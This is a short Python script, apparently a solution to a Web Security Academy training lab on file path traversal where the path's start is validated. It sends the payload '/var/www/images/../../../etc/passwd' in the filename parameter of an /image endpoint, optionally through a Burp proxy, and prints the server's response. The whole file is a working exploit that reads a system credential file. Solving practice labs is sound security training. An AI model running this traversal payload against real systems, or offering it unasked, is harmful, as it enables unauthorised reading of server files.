# python path_traversal_solution_5.py -t https://0a6100a60420ae9181861652003200d0.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class PathTraversalExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def exploit(self):
        payload = '/var/www/images/../../../etc/passwd'
        url = self.url + f'/image?filename={payload}'
        print(f"[-] Debug {url}")
        res = self.session.get(url)
        return res.text

def main():
    parser = argparse.ArgumentParser(description="Lab: File path traversal, validation of start of path")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = PathTraversalExploit(args.target, args.proxy)

    results = exploit_bot.exploit()
    print(f"\n[*] Results exploit")
    print(results)

if __name__ == "__main__":
    main()